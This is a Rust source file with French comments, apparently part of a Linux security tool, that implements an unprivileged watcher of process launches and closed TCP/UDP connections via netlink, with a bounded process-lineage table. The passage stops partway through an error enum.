//! Le veilleur : ce qui se passe entre deux passes de la surveillance horaire. La surveillance prend une photo par
//! heure ; un programme ou une connexion qui vit moins d'une heure entre deux photos n'y est jamais vu. Le veilleur
//! écoute trois flux que le noyau Linux ouvre aux comptes ordinaires, sans root ni eBPF, et sans aucun code chargé dans
//! le noyau :
//! - le connecteur de processus (NETLINK_CONNECTOR, groupe CN_IDX_PROC ; Linux 6.6 et plus sans droits) : chaque
//!   fork, exec et fin de processus, de tous les comptes, même de quelques millisecondes ;
//! - les fins de prises de sock_diag (groupes « destroy ») : chaque connexion TCP ou UDP au moment où elle se ferme,
//!   adresses et ports, même brève ;
//! - fanotify en groupe de notification (Linux 5.13 et plus sans droits, `veilleur_fichiers`) : chaque fichier fermé
//!   après écriture ou arrivé par renommage dans Téléchargements, le Bureau, ~/.local/bin ou ~/.config/autostart
//!   (enfants directs seulement), examiné par le moteur de Vanguard et suivi par le blocage.
//!
//! Ce qu'il ne voit pas, et dit tel quel : l'événement de lancement ne porte que le numéro du processus, et un
//! programme de quelques millisecondes peut être parti avant qu'on lise /proc (il est compté « parti », jamais jugé
//! sain) ; le programme d'une connexion fermée n'est jamais connu (le noyau ne donne ni le compte ni la prise à ce
//! moment-là).
//!
//! Il n'envoie rien. Les programmes sont jugés par la voie des sources de menaces (`protection::sources` : les
//! empreintes récentes de MalwareBazaar, haché depuis l'inode que le noyau a lancé, puis les fonctions de COM-PRG-001),
//! les connexions par les serveurs de commande des listes déjà téléchargées ; ce qui est grave va au journal du
//! tableau de bord et en notification, à débit borné. Il n'arrête que le CERTAIN (empreinte connue, ou marque d'essai
//! EICAR dans un exécutable) d'un programme du compte, et seulement avec l'accord de la personne et la protection
//! active : par le même chemin que le rançongiciel (gel de la lignée et des autres copies en marche du même fichier,
//! preuve, arrêt et quarantaine par le blocage, sous ses garde-fous) ; jamais un programme du système, un processus
//! critique, Vanguard, un accès à distance pendant une session, ni un fichier hors des dossiers du compte ou installé
//! (/opt, Flatpak, Steam, AppImage : une alerte seulement). Un programme d'un autre compte, setuid ou qui se rend
//! illisible (non « dumpable », fichier sans droit de lecture) n'est pas lu : le bilan et « Bloquer » le voient. Il ne
//! lit, de chaque processus, que
//! `/proc/<pid>/exe`, cmdline et status : jamais les fichiers des agents d'IA (conversations, history.jsonl,
//! shell-snapshots), ni rien d'autre de leur dossier.
//!
//! Le service est une unité systemd de l'utilisateur, Type=simple, coupée par défaut et posée seulement après accord
//! (`vanguard veilleur on`) ; `vanguard veilleur off` la retire exactement.

#![warn(clippy::arithmetic_side_effects, clippy::as_conversions)]
// FFI de libc : prises netlink et poll du veilleur, signaux (sigaction).
#![allow(unsafe_code)]

use std::collections::{HashMap, HashSet, VecDeque};
use std::io::{IsTerminal, Read};
use std::net::{IpAddr, SocketAddr};
use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};

use crate::langue::Reponse;
use crate::machine::chasse::{self, EnMarche};
use crate::machine::regles::{Os, regle};
use crate::machine::{Constat, alerte, impossible, ok};
use crate::protection::rancongiciel::score::{self, Copies, Verdict};
use crate::protection::rancongiciel::{Reglages, attribution::Attribution, reponse, veille};
use crate::protection::sortantes::ServeursDeCommande;
use crate::reseau::tableau::{self, Genre};
use crate::risk::Niveau;
use crate::ui::{GRIS, RESET, VERT, afficher_aligne, couleur, demander, titre};
use crate::voulues::{self, Defense};
use crate::{tr, trf, trp};

use super::veilleur_fichiers as fichiers;

regle!(
    "LNX-SUR-001",
    Os::Linux,
    380,
    (
        "veilleur des lancements et des connexions",
        "watcher of launches and connections"
    ),
    &["CIS Controls v8 8.8"],
    || vec![constat()]
);

/// Le nom de l'unité de l'utilisateur.
pub(crate) const UNITE: &str = "vanguard-veilleur.service";
/// L'état que le service réécrit dans le dossier de données, et la note du choix de la personne : la désinstallation
/// les garde si le veilleur reste alors que le dossier part.
pub(crate) const ETAT: &str = crate::sceau::VEILLEUR_ETAT;
pub(crate) const VOULU: &str = "veilleur-voulu";
/// La note que « on » a créé le dossier des unités de l'utilisateur (~/.config/systemd/user) : « off » ne retire que
/// celui-là, et seulement vide. Un dossier qui existait avant reste, même vide : tout s'annule exactement.
const DOSSIER_UNITES_CREE: &str = "veilleur-dossier-unites-cree";
/// La note du choix de surveiller aussi les dossiers personnels contre les rançongiciels (accord séparé, dans le même
/// « on » que le veilleur) : présent = la veille anti-rançongiciel est voulue.
pub(crate) const RANCON_VOULU: &str = "rancongiciel-voulu";
/// La sortie d'un refus (noyau trop ancien, abonnement refusé, root) : l'unité ne le relance pas
/// (RestartPreventExitStatus), puisque relancer n'y changerait rien.
const SORTIE_REFUS: i32 = 77;

// ───────────────────────────── Décodage, pur ─────────────────────────────

const NETLINK_CONNECTOR: i32 = 11;
const NETLINK_SOCK_DIAG: i32 = 4;
const CN_IDX_PROC: u32 = 1;
const CN_VAL_PROC: u32 = 1;
const NLMSG_DONE: u16 = 3;
const PROC_CN_MCAST_LISTEN: u32 = 1;
const PROC_CN_MCAST_IGNORE: u32 = 2;
const PROC_EVENT_NONE: u32 = 0;
const PROC_EVENT_FORK: u32 = 1;
const PROC_EVENT_EXEC: u32 = 2;
const PROC_EVENT_EXIT: u32 = 0x8000_0000;
const SOCK_DIAG_BY_FAMILY: u16 = 20;
const INET_DIAG_PROTOCOL: u16 = 10;
/// Les quatre groupes « destroy » de sock_diag : TCP et UDP, IPv4 et IPv6.
const GROUPES_FINS_DE_PRISES: u32 = 0xF;
const AF_INET: u8 = 2;
const AF_INET6: u8 = 10;

/// La demande d'abonnement (`PROC_CN_MCAST_LISTEN`) ou de désabonnement (`PROC_CN_MCAST_IGNORE`) au connecteur de
/// processus : en-tête netlink (16 octets), cn_msg (20), puis l'opération sur 4 octets. Pas la forme à 8 octets avec
/// un filtre : le filtre jette aussi l'accusé (relevé), et l'abonnement ne se prouverait plus. `jeton` va dans les
/// numéros et dans le champ ack de cn_msg : le noyau renvoie ack + 1 dans son accusé.
fn demande_abonnement(op: u32, jeton: u32) -> [u8; 40] {
    let mut d = [0u8; 40];
    d[0..4].copy_from_slice(&40u32.to_ne_bytes());
    d[4..6].copy_from_slice(&NLMSG_DONE.to_ne_bytes());
    d[8..12].copy_from_slice(&jeton.to_ne_bytes());
    d[16..20].copy_from_slice(&CN_IDX_PROC.to_ne_bytes());
    d[20..24].copy_from_slice(&CN_VAL_PROC.to_ne_bytes());
    d[24..28].copy_from_slice(&jeton.to_ne_bytes());
    d[28..32].copy_from_slice(&jeton.to_ne_bytes());
    d[32..34].copy_from_slice(&4u16.to_ne_bytes());
    d[36..40].copy_from_slice(&op.to_ne_bytes());
    d
}

/// Un événement du connecteur de processus.
#[derive(Debug, Clone, PartialEq, Eq)]
enum EvenementProc {
    /// La réponse à une demande d'abonnement : son numéro (celui du compteur du noyau, pas le nôtre), `ack` (le
    /// nôtre plus un) et l'erreur du noyau.
    Accuse { seq: u32, ack: u32, err: u32 },
    /// Un processus en a créé un autre (les fils d'un même processus sont laissés de côté).
    Fourche { parent: u32, enfant: u32 },
    /// Un processus a lancé un programme (exec).
    Lancement { pid: u32 },
    /// Un processus s'est terminé ; `parent` quand le noyau le donne.
    Fin { pid: u32, parent: Option<u32>, code: u32 },
    /// Le reste (changement de compte, de nom, copie de mémoire…) : rien à en faire ici.
    Autre,
}

fn u32_a(octets: &[u8], pos: usize) -> Option<u32> {
    Some(u32::from_ne_bytes(
        octets.get(pos..pos.checked_add(4)?)?.try_into().ok()?,
    ))
}

/// Les événements d'un morceau reçu du connecteur. Chaque message : nlmsghdr de type NLMSG_DONE, cn_msg (idx et val à
/// 1, puis seq, ack, longueur des données) et proc_event (what, cpu, horodatage, puis les données propres à
/// l'événement, à 16 octets de son début). Un message tronqué ou étranger est ignoré, jamais deviné.
fn lire_evenements_proc(octets: &[u8]) -> Vec<EvenementProc> {
    let mut evenements = Vec::new();
    for (genre, corps) in crate::reseau::scan::messages_netlink(octets) {
        if genre != NLMSG_DONE {
            continue;
        }
        // Les 20 octets d'en-tête en tableau : des indices constants, que le compilateur sait dans les bornes.
        let Some(tete) = corps.first_chunk::<20>() else {
            continue;
        };
        let (Some(idx), Some(val), Some(seq), Some(ack)) =
            (u32_a(corps, 0), u32_a(corps, 4), u32_a(corps, 8), u32_a(corps, 12))
        else {
            continue;
        };
        let longueur = usize::from(u16::from_ne_bytes([tete[16], tete[17]]));
        if idx != CN_IDX_PROC || val != CN_VAL_PROC {
            continue;
        }
        let Some(donnees) = corps.get(20..20 + longueur) else {
            continue;
        };
        let Some(what) = u32_a(donnees, 0) else {
            continue;
        };
        let champ = |pos: usize| u32_a(donnees, pos.checked_add(16)?);
        let evenement = match what {
            PROC_EVENT_NONE => champ(0).map(|err| EvenementProc::Accuse { seq, ack, err }),
            PROC_EVENT_FORK => match (champ(4), champ(8), champ(12)) {
                // Un fil (pid ≠ tgid) n'est pas un nouveau processus.
                (Some(parent), Some(pid), Some(tgid)) if pid == tgid => {
                    Some(EvenementProc::Fourche { parent, enfant: tgid })
                }
                (Some(_), Some(_), Some(_)) => Some(EvenementProc::Autre),
                _ => None,
            },
            PROC_EVENT_EXEC => champ(4).map(|pid| EvenementProc::Lancement { pid }),
            PROC_EVENT_EXIT => match (champ(0), champ(4), champ(8)) {
                (Some(pid), Some(tgid), Some(code)) if pid == tgid => Some(EvenementProc::Fin {
                    pid,
                    parent: champ(20).filter(|&p| p != 0),
                    code,
                }),
                (Some(_), Some(_), Some(_)) => Some(EvenementProc::Autre),
                _ => None,
            },
            _ => Some(EvenementProc::Autre),
        };
        evenements.extend(evenement);
    }
    evenements
}

/// Une prise TCP ou UDP qui vient de se fermer. `locale` est toujours le côté de cet ordinateur.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct FinPrise {
    /// 6 (TCP) ou 17 (UDP) ; `None` si le noyau ne l'a pas dit.
    pub protocole: Option<u8>,
    pub locale: SocketAddr,
    pub distante: SocketAddr,
    pub etat: u8,
}

/// Les fins de prises d'un morceau reçu de sock_diag : inet_diag_msg (72 octets : famille, état, ports dans l'ordre
/// du réseau, adresses sur 16 octets…) puis ses attributs, dont le protocole. Une adresse IPv4 vue par une prise
/// IPv6 (« ::ffff:192.0.2.1 ») est ramenée à sa forme IPv4, celle des listes.
fn lire_fins_de_prises(octets: &[u8]) -> Vec<FinPrise> {
    let mut fins = Vec::new();
    for (genre, corps) in crate::reseau::scan::messages_netlink(octets) {
        if genre != SOCK_DIAG_BY_FAMILY {
            continue;
        }
        // Les 72 premiers octets en tableau : des indices constants, que le compilateur sait dans les bornes.
        let Some(tete) = corps.first_chunk::<72>() else {
            continue;
        };
        // Le champ d'adresse fait 16 octets ; une IPv4 en occupe les 4 premiers.
        let adresse = |champ: &[u8]| -> Option<IpAddr> {
            match tete[0] {
                AF_INET => Some(IpAddr::from(*champ.first_chunk::<4>()?)),
                AF_INET6 => Some(IpAddr::from(<[u8; 16]>::try_from(champ).ok()?).to_canonical()),
                _ => None,
            }
        };
        let (Some(source), Some(destination)) = (adresse(&tete[8..24]), adresse(&tete[24..40])) else {
            continue;
        };
        let mut protocole = None;
        let mut pos = 72;
        while let Some(&[l0, l1, g0, g1]) = corps.get(pos..).and_then(|r| r.first_chunk::<4>()) {
            let longueur = usize::from(u16::from_ne_bytes([l0, l1]));
            if longueur < 4 {
                break;
            }
            if u16::from_ne_bytes([g0, g1]) == INET_DIAG_PROTOCOL && longueur >= 5 {
                protocole = pos.checked_add(4).and_then(|i| corps.get(i)).copied();
            }
            // Un attribut dont l'alignement déborderait : la suite ne se lit plus.
            let Some(suite) = longueur.checked_next_multiple_of(4).and_then(|l| pos.checked_add(l)) else {
                break;
            };
            pos = suite;
        }
        fins.push(FinPrise {
            protocole,
            locale: SocketAddr::new(source, u16::from_be_bytes([tete[4], tete[5]])),
            distante: SocketAddr::new(destination, u16::from_be_bytes([tete[6], tete[7]])),
            etat: tete[1],
        });
    }
    fins
}

/// La version du noyau (« 6.10.2-arch1-1 ») suffit-elle ? Linux 6.6 est le premier qui ouvre le connecteur de
/// processus aux comptes ordinaires. `None` : version illisible.
fn noyau_suffisant(release: &str) -> Option<bool> {
    let mut morceaux = release.trim().split('.');
    let nombre = |m: Option<&str>| -> Option<u32> {
        let m = m?;
        let fin = m.find(|c: char| !c.is_ascii_digit()).unwrap_or(m.len());
        m[..fin].parse().ok()
    };
    let majeur = nombre(morceaux.next())?;
    let mineur = nombre(morceaux.next())?;
    Some((majeur, mineur) >= (6, 6))
}

fn release_du_noyau() -> Option<String> {
    crate::socle::lire_texte("/proc/sys/kernel/osrelease")
        .ok()
        .map(|r| r.trim().to_string())
}

/// La ligne de commande de `/proc/<pid>/cmdline` : ses morceaux séparés par NUL, joints par une espace, comme la chasse
/// les lit. `None` : vide (processus terminé, ou fil du noyau).
fn ligne_de_commande(octets: &[u8]) -> Option<String> {
    let ligne = octets
        .split(|&b| b == 0)
        .filter(|m| !m.is_empty())
        .map(String::from_utf8_lossy)
        .collect::<Vec<_>>()
        .join(" ");
    (!ligne.is_empty()).then_some(ligne)
}

/// Ce qu'on a pu lire d'un programme au moment de son lancement.
#[derive(Debug, Clone)]
pub(crate) enum Lecture {
    /// Son programme ou sa ligne de commande (ceux d'un autre compte : la ligne seule).
    Complet(EnMarche),
    /// Seulement son nom court, donné par le noyau (programme déjà terminé, pas encore ramassé par son parent).
    NomSeul(EnMarche),
    /// Plus rien : parti avant qu'on le lise. Jamais jugé, jamais compté comme sain.
    Parti,
    /// Pas lu du tout : une rafale de lancements (plus de `LECTURES_PAR_SECONDE`).
    NonLu,
}

/// La lecture d'un processus, d'après ce que /proc a rendu : le lien exe, cmdline et status. Un processus terminé
/// mais pas encore ramassé (« zombie ») n'a plus ni programme ni ligne de commande, mais encore son nom.
fn lecture_de(pid: u32, exe: Option<String>, cmdline: Option<&[u8]>, status: Option<&str>) -> Lecture {
    let champ = |nom: &str| status.and_then(|s| s.lines().find_map(|l| l.strip_prefix(nom)).map(str::trim));
    let nom = champ("Name:").map(str::to_string);
    let parent = champ("PPid:").and_then(|p| p.parse().ok()).filter(|&p: &u32| p != 0);
    let zombie = champ("State:").is_some_and(|e| e.starts_with('Z') || e.starts_with('X'));
    // La ligne jointe sur la borne seule (l'octet de plus ne sert qu'à savoir si elle est coupée) ; les arguments
    // découpés aux NUL, pour les agents d'IA.
    let borne = cmdline.map(|c| c.get(..CMDLINE_MAX).unwrap_or(c));
    let ligne = borne.and_then(ligne_de_commande);
    let argv = cmdline.map(crate::machine::agents_ia::lancement::argv_des_octets);
    let nom_seul = |nom: String| {
        Lecture::NomSeul(EnMarche {
            pid,
            parent,
            nom,
            ..EnMarche::default()
        })
    };
    if zombie || (ligne.is_none() && exe.is_none()) {
        return nom.map_or(Lecture::Parti, nom_seul);
    }
    let sans_fichier = exe.as_deref().is_some_and(|l| l.ends_with(" (deleted)"));
    let chemin = exe.map(|l| l.strip_suffix(" (deleted)").map_or_else(|| l.clone(), str::to_string));
    let nom = nom.unwrap_or_else(|| {
        let premier = chemin
            .as_deref()
            .or_else(|| ligne.as_deref().and_then(|l| l.split_whitespace().next()))
            .unwrap_or("");
        chasse::nom_de_fichier(premier).to_string()
    });
    Lecture::Complet(EnMarche {
        pid,
        parent,
        nom,
        chemin,
        ligne,
        argv,
        sans_fichier,
        ne: None,
    })
}

// ───────────────────────────── Table des processus, bornée ─────────────────────────────

/// Au plus tant de processus connus (environ 1 Mio) : au-delà, les disparus sont balayés, puis les plus anciens
/// oubliés. Un ordinateur de maison en a quelques centaines.
const TABLE_MAX: usize = 16_384;
/// Ce qui reste au plus après un balayage de la table pleine : 7/8. Le balayage suivant n'a lieu qu'après au moins
/// TABLE_MAX/8 nouvelles fiches, même quand tous les processus vivent (une fork bomb) ; sinon chaque fourche coûterait
/// un stat par fiche, 16 384, et le veilleur prendrait un retard sans fin.
const TABLE_APRES_BALAYAGE: usize = TABLE_MAX / 8 * 7;
/// Un nom de processus du noyau fait 15 octets ; on en garde 16 au plus, contre un nom fabriqué.
const NOM_MAX: usize = 16;
/// La lignée montrée : le programme et trois ancêtres au plus (« npm → node → sh »).
const LIGNEE_MAX: usize = 4;
/// Les parents remontés au plus pour reconnaître Vanguard : une lignée plus longue n'est pas de lui.
const CHAINE_MAX: usize = 64;

#[derive(Debug, Clone)]
struct Fiche {
    parent: Option<u32>,
    nom: String,
    /// Vanguard lui-même (son programme, ou le veilleur) : une racine. La marque ne passe pas aux enfants : un
    /// descendant est « de Vanguard » tant que la chaîne de ses parents connus mène à une racine encore là.
    racine: bool,
    /// Le compte des entrées quand ce processus est devenu une racine à son dernier lancement : seuls les enfants entrés
    /// après sont de lui. `u64::MAX` : un porteur (`Table::lancement`), dont aucun enfant n'est de Vanguard, ni lui.
    racine_depuis: u64,
    /// Sa naissance a été vue (une fourche) : sinon, rien ne dit qu'il est né après que son parent est devenu
    /// Vanguard (fiche lue au départ, ou oubliée puis refaite à un lancement).
    nee_vue: bool,
    /// Son numéro d'entrée, pour que l'éviction des plus anciens ne retire pas une fiche reprise depuis.
    entree: u64,
    /// Le départ du processus quand il a été reconnu Vanguard (`processus::debut`) : après un oubli, une racine dont
    /// la fin a pu être perdue se revoit sur ce départ (`Table::revoir_les_racines`). `None` : inconnu.
    debut: Option<u64>,
}

/// Ce que le veilleur sait des processus : de quoi remonter une lignée et reconnaître Vanguard. Bornée.
#[derive(Debug, Default)]
struct Table {
    fiches: HashMap<u32, Fiche>,
    ordre: VecDeque<(u32, u64)>,
    entrees: u64,
    /// Le compte des entrées au dernier oubli (fiches balayées ou évincées, événements perdus) : une fiche entrée avant
    /// peut avoir perdu la trace d'un enfant.
    oubli: u64,
    /// Un oubli depuis la dernière revue des racines (`revoir_les_racines`) : la fin d'une racine a pu être perdue.
    a_revoir: bool,
    /// Des événements sont perdus et la file du connecteur n'a pas encore été vue vide (`perdus`, `file_videe`) : le
    /// noyau signale la perte une seule fois (ENOBUFS), puis jette en silence tout ce qui arrive tant que la file
    /// n'est pas vidée (relecture adverse du lot L2(b), 5e ronde, S1).
    pertes: bool,
}

fn nom_borne(nom: &str) -> String {
    let mut fin = nom.len().min(NOM_MAX);
    // 0 est toujours une frontière : la boucle s'arrête avant.
    while !nom.is_char_boundary(fin) {
        fin = fin.saturating_sub(1);
    }
    nom[..fin].to_string()
}

impl Table {
    fn inserer(&mut self, pid: u32, parent: Option<u32>, nom: &str, racine: bool, vivant: &dyn Fn(u32) -> bool) {
        if !self.fiches.contains_key(&pid) && self.fiches.len() >= TABLE_MAX {
            self.faire_de_la_place(vivant);
        }
        self.entrees = self.entrees.saturating_add(1);
        self.fiches.insert(
            pid,
            Fiche {
                parent,
                nom: nom_borne(nom),
                racine,
                racine_depuis: self.entrees,
                nee_vue: false,
                entree: self.entrees,
                debut: None,
            },
        );
        self.ordre.push_back((pid, self.entrees));
        // L'ordre garde aussi les entrées retirées depuis : il est refait quand il devient deux fois trop long.
        if self.ordre.len() > 2 * TABLE_MAX {
            let fiches = &self.fiches;
            self.ordre
                .retain(|(p, entree)| fiches.get(p).is_some_and(|f| f.entree == *entree));
        }
    }

    /// La table est pleine : les disparus sont balayés, puis, si elle reste au-dessus de 7/8, les plus anciens sont
    /// oubliés d'un coup jusqu'à 7/8. Les racines (Vanguard) passent leur tour ; elles ne sont oubliées qu'en dernier
    /// recours, si la table n'était faite que d'elles.
    fn faire_de_la_place(&mut self, vivant: &dyn Fn(u32) -> bool) {
        // Un mort balayé ici n'a pas encore vu sa fin traitée : il peut être l'enfant vivant d'un porteur au moment où
        // son lancement en Vanguard sera lu.
        self.oublier();
        self.fiches.retain(|&p, _| vivant(p));
        let mut a_voir = self.ordre.len();
        while self.fiches.len() > TABLE_APRES_BALAYAGE && a_voir > 0 {
            a_voir = a_voir.saturating_sub(1);
            let Some((p, entree)) = self.ordre.pop_front() else {
                break;
            };
            match self.fiches.get(&p) {
                Some(f) if f.entree == entree && f.racine => self.ordre.push_back((p, entree)),
                Some(f) if f.entree == entree => {
                    self.fiches.remove(&p);
                }
                _ => {}
            }
        }
        while self.fiches.len() >= TABLE_MAX {
            let Some((p, entree)) = self.ordre.pop_front() else {
                break;
            };
            if self.fiches.get(&p).is_some_and(|f| f.entree == entree) {
                self.fiches.remove(&p);
            }
        }
    }

    fn fourche(&mut self, parent: u32, enfant: u32, vivant: &dyn Fn(u32) -> bool) {
        self.oublier_si_pertes();
        let nom = self.fiches.get(&parent).map_or_default(|f| f.nom.clone());
        self.inserer(enfant, Some(parent), &nom, false, vivant);
        if let Some(f) = self.fiches.get_mut(&enfant) {
            f.nee_vue = true;
        }
    }

    /// Des fiches ont pu perdre la trace d'enfants (éviction, événements perdus).
    fn oublier(&mut self) {
        self.oubli = self.entrees;
        self.a_revoir = true;
    }

    /// ENOBUFS : des événements perdus, et d'autres jetés en silence jusqu'à ce que la file soit vue vide.
    fn perdus(&mut self) {
        self.pertes = true;
        self.oublier();
    }

    /// La file du connecteur vue vide : les pertes muettes sont finies ; un dernier oubli couvre ce qui a été jeté
    /// depuis le dernier événement lu.
    fn file_videe(&mut self) {
        if std::mem::take(&mut self.pertes) {
            self.oublier();
        }
    }

    /// Ce que dit la file du connecteur. Une perte (ENOBUFS) : une fourche perdue, l'enfant vivant d'un futur porteur
    /// peut manquer à la table ; une fin perdue, une racine partie dont le numéro est peut-être repris ; d'autres
    /// seront jetés sans rien dire jusqu'à la file vue vide. Seul EAGAIN dit la file vide ; EINTR ou un message vide,
    /// non.
    fn suivre_la_file(&mut self, recu: &Recu, encore: &dyn Fn(u32, Option<u64>) -> bool) {
        match recu {
            Recu::Perdus => self.perdus(),
            Recu::Vide => self.file_videe(),
            Recu::Octets(_) | Recu::Interrompu | Recu::Erreur(_) => {}
        }
        self.revoir_les_racines(encore);
    }

    /// Pendant des pertes, chaque événement peut suivre des événements jetés (une fin, une fourche, un numéro repris) :
    /// la table oublie avant de le porter, et les racines seront revues.
    fn oublier_si_pertes(&mut self) {
        if self.pertes {
            self.oublier();
        }
    }

    /// Le départ de `pid`, reconnu Vanguard à ce départ.
    fn noter_debut(&mut self, pid: u32, debut: Option<u64>) {
        if let Some(f) = self.fiches.get_mut(&pid) {
            f.debut = debut;
        }
    }

    /// Après un oubli (événements perdus, balayage) : la fin d'une racine a pu être perdue, et son numéro repris par
    /// un autre processus, dont les enfants passeraient la marque (relecture adverse du lot L2(b), 4e ronde, R2).
    /// Chaque racine qui passe encore la marque est revue : `encore(pid, debut)` dit si c'est toujours le même
    /// processus (même départ), toujours Vanguard ; sinon, un porteur. Rien à revoir sans oubli.
    fn revoir_les_racines(&mut self, encore: &dyn Fn(u32, Option<u64>) -> bool) {
        // Pendant des pertes, rien ne passe la marque (`de_vanguard`) : la revue attend la file vue vide, une seule
        // fois, au lieu d'être refaite à chaque événement d'une rafale (relecture adverse du lot L2(b), 6e ronde, T2).
        if self.pertes || !std::mem::take(&mut self.a_revoir) {
            return;
        }
        let a_voir: Vec<(u32, Option<u64>)> = self
            .fiches
            .iter()
            .filter(|(_, f)| f.racine && f.racine_depuis != u64::MAX)
            .map(|(&p, f)| (p, f.debut))
            .collect();
        for (p, debut) in a_voir {
            if !encore(p, debut) {
                self.porteur(p);
            }
        }
    }

    /// Une fiche de la table a `pid` pour parent.
    fn a_des_enfants(&self, pid: u32) -> bool {
        self.fiches.iter().any(|(&p, f)| p != pid && f.parent == Some(pid))
    }

    /// Un lancement : le nom et le parent lus (s'ils l'ont été), et `racine` si le programme est celui de Vanguard.
    /// Rien n'est repris de la marque d'avant : un processus qui lance autre chose que Vanguard n'est plus une racine.
    ///
    /// Devenu (ou relancé en) Vanguard à ce lancement : seuls les enfants entrés après sont de lui (`racine_depuis`,
    /// remis à chaque lancement : lu en retard, le premier d'une suite d'exec voit déjà l'image du dernier, et les
    /// enfants nés entre deux passaient). Un porteur, qui a peut-être un enfant vivant à ce moment (`enfants_vus` :
    /// `/proc/<pid>/task/*/children` non vide ou illisible ; une fiche dont il est le parent ; sa fiche absente ou
    /// d'avant un oubli), ne passe jamais la marque, et n'est pas de Vanguard lui-même : cet enfant d'avant l'exec
    /// peut lui donner des frères (clone avec CLONE_PARENT, que le noyau annonce comme des fourches du porteur), ou
    /// ses orphelins (PR_SET_CHILD_SUBREAPER survit à l'exec), que rien ne distingue des siens (relecture adverse du
    /// lot L2(b), 3e ronde, A et B). Au pire, ce Vanguard-là voit ce qu'il lance jugé : une alerte de trop.
    fn lancement(
        &mut self,
        pid: u32,
        lu: Option<&EnMarche>,
        racine: bool,
        enfants_vus: bool,
        vivant: &dyn Fn(u32) -> bool,
    ) {
        self.oublier_si_pertes();
        let ancienne = self.fiches.get(&pid).cloned();
        let porteur = racine
            && (enfants_vus || self.a_des_enfants(pid) || ancienne.as_ref().is_none_or(|f| f.entree <= self.oubli));
        let parent = lu.and_then(|p| p.parent).or(ancienne.as_ref().and_then(|f| f.parent));
        let nom = lu.map_or_else(
            || ancienne.as_ref().map_or_default(|f| f.nom.clone()),
            |p| p.nom.clone(),
        );
        match self.fiches.get_mut(&pid) {
            Some(f) => {
                f.parent = parent;
                f.nom = nom_borne(&nom);
                f.racine = racine;
                f.racine_depuis = self.entrees;
            }
            None => self.inserer(pid, parent, &nom, racine, vivant),
        }
        if porteur {
            self.porteur(pid);
        }
    }

    /// À l'ouverture : chaque racine qui a des enfants, dans la table ou chez le noyau (`enfants_de` :
    /// `processus::enfants`, illisible compté comme « peut-être »), est un porteur. La table seule ne suffit pas : le
    /// relevé du départ (`chasse::en_marche`) laisse de côté un processus sans ligne de commande ni programme lisible,
    /// et cet enfant caché d'avant l'exec pourrait ensuite donner des frères à la racine (CLONE_PARENT ; relecture
    /// adverse du lot L2(b), 4e ronde, R1). `moi` (ce processus) seulement si `moi_porteur` (des enfants au début de
    /// `main`, ou illisibles), ses enfants d'après étant les siens.
    fn porteurs_au_depart(&mut self, moi: u32, moi_porteur: bool, enfants_de: &dyn Fn(u32) -> Option<Vec<u32>>) {
        let porteurs: Vec<u32> = self
            .fiches
            .iter()
            .filter(|&(&p, f)| {
                f.racine
                    && if p == moi {
                        moi_porteur
                    } else {
                        self.a_des_enfants(p) || enfants_de(p).is_none_or(|e| !e.is_empty())
                    }
            })
            .map(|(&p, _)| p)
            .collect();
        for p in porteurs {
            self.porteur(p);
        }
    }

    /// `pid` ne passe plus jamais la marque, ni ne la porte.
    fn porteur(&mut self, pid: u32) {
        if let Some(f) = self.fiches.get_mut(&pid) {
            f.racine_depuis = u64::MAX;
        }
    }

    fn fin(&mut self, pid: u32) {
        self.fiches.remove(&pid);
    }

    /// Vanguard, ou lancé par lui : la chaîne des parents connus mène à une racine encore là (`CHAINE_MAX` maillons
    /// au plus, arrêtée sur une boucle). La fin d'un intermédiaire retire sa fiche et coupe la chaîne : le navigateur
    /// ouvert par Vanguard (par xdg-open), rattaché ailleurs quand xdg-open se termine, est alors jugé, comme le
    /// bilan le juge sur l'arbre du moment.
    ///
    /// Chaque maillon sous la racine doit être né sous les yeux du veilleur (`nee_vue`) après qu'elle est devenue
    /// Vanguard (`racine_depuis`) : un programme qui lance un enfant puis se remplace (exec) par une image de Vanguard
    /// ne lui passe pas la marque (relecture adverse du lot L2(b), 2e ronde, N1). Une fiche lue au départ, ou oubliée
    /// puis refaite, ne la reçoit pas non plus : jugée, au pire une alerte de trop.
    fn de_vanguard(&self, pid: u32) -> bool {
        // Pendant des pertes, une racine partie peut avoir son numéro repris sans que rien ne soit lu, et elle n'est
        // revue qu'à la file vue vide : rien ne passe la marque jusque-là. Au pire, des alertes de trop pendant une
        // rafale.
        if self.pertes {
            return false;
        }
        let mut vus = HashSet::new();
        let mut courant = Some(pid);
        // La plus ancienne entrée des maillons sous la racine (aucun encore : u64::MAX).
        let mut plus_ancienne = u64::MAX;
        while let Some(p) = courant
            && vus.len() < CHAINE_MAX
            && vus.insert(p)
        {
            let Some(f) = self.fiches.get(&p) else {
                return false;
            };
            if f.racine {
                return plus_ancienne > f.racine_depuis;
            }
            // Né avant un oubli : sa fin a pu être perdue et son numéro repris par un autre processus, dont tout ce
            // qu'il lance remonterait à une racine vivante (relecture adverse du lot L2(b), 5e ronde, S2).
            if !f.nee_vue || f.entree <= self.oubli {
                return false;
            }
            plus_ancienne = plus_ancienne.min(f.entree);
            courant = f.parent;
        }
        false
    }

    fn parent(&self, pid: u32) -> Option<u32> {
        self.fiches.get(&pid).and_then(|f| f.parent)
    }

    /// Les ancêtres de `pid` connus de la table (numéro, nom), du parent au plus ancien : `CHAINE_MAX` au plus,
    /// arrêtée sur une boucle de parents ou une fiche manquante.
    fn ancetres(&self, pid: u32) -> Vec<(u32, String)> {
        let mut trouves = Vec::new();
        let mut vus = HashSet::from([pid]);
        let mut courant = self.parent(pid);
        while let Some(p) = courant
            && trouves.len() < CHAINE_MAX
            && vus.insert(p)
        {
            let Some(f) = self.fiches.get(&p) else { break };
            trouves.push((p, f.nom.clone()));
            courant = f.parent;
        }
        trouves
    }

    /// Les noms de la lignée, de l'ancêtre au programme : quatre au plus, arrêtée sur une boucle de parents.
    fn lignee(&self, pid: u32) -> Vec<String> {
        let mut noms = Vec::new();
        let mut vus = HashSet::new();
        let mut courant = Some(pid);
        while let Some(p) = courant
            && noms.len() < LIGNEE_MAX
            && vus.insert(p)
        {
            let Some(f) = self.fiches.get(&p) else { break };
            noms.push(if f.nom.is_empty() {
                format!("PID {p}")
            } else {
                f.nom.clone()
            });
            courant = f.parent;
        }
        noms.reverse();
        noms
    }
}

// ───────────────────────────── Prises netlink, par libc ─────────────────────────────

/// Pourquoi le veilleur ne peut pas s'ouvrir.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum Refus {
